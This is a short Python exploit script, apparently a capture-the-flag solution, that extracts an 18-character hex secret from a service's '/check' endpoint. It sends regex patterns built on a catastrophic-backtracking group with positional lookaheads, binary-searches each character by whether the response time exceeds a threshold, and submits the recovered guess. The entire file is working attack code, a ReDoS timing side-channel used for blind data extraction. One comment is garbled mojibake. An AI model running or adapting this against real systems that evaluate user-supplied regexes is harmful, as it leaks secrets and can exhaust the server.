#!/usr/bin/env python3
import requests
import time

ALPHABET = "0123456789abcdef"
SECRET_LEN = 18
SERV = "http://HOST:PORT"


def get_remaining(session):
    try:
        r = session.post(SERV + "/check", json={"pattern": "^(?:[0-9a-f]+)+$"}, timeout=20)
        return float(r.json()["elapsed_ms"]), r.json().get("requests_remaining")
    except Exception:
        return None, None


def check_raw(session, pat, timeout=25):
    deadline = time.time() + 30
    last = None
    while time.time() < deadline:
        try:
            r = session.post(SERV + "/check", json={"pattern": pat}, timeout=timeout)
            if r.status_code == 200:
                j = r.json()
                return float(j["elapsed_ms"]), j.get("requests_remaining")
        except Exception as e:
            last = repr(e)[:80]
        # СЃРѕР·РґР°С‚СЊ СЃРІРµР¶СѓСЋ СЃРµСЃСЃРёСЋ РїРѕСЃР»Рµ СЃР±СЂРѕСЃР°
        try:
            session.close()
        except Exception:
            pass
        session = requests.Session()
        time.sleep(0.5)
    raise RuntimeError("check failed even after retries: %s pattern=%s" % (last, pat))


def main():
    session = requests.Session()
    r = session.get(SERV + "/", timeout=20)
    print("reachable:", r.status_code)

    baset, rem = get_remaining(session)
    print("start rem:", rem, "baset:", baset)

    recovered = ""
    for pos in range(SECRET_LEN):
        cands = list(ALPHABET)
        while len(cands) > 1:
            mid = len(cands) // 2
            left = cands[:mid]
            pat = "^(?=.{%d}[%s])(?:[0-9a-f]+)+$" % (pos, "".join(left))
            t, rem = check_raw(session, pat)
            slow = t > 3.0
            cands = left if slow else cands[mid:]
            print("pos=%d t=%.2f slow=%s cand=%s rem=%s" % (pos + 1, t, slow, "".join(cands), rem), flush=True)
        recovered += cands[0]
        print("+ prefix:", recovered, flush=True)

    print("guess:", recovered)
    r = session.post(SERV + "/submit", json={"guess": recovered}, timeout=25)
    print("submit:", r.status_code, r.text[:300])


if __name__ == "__main__":
    main()
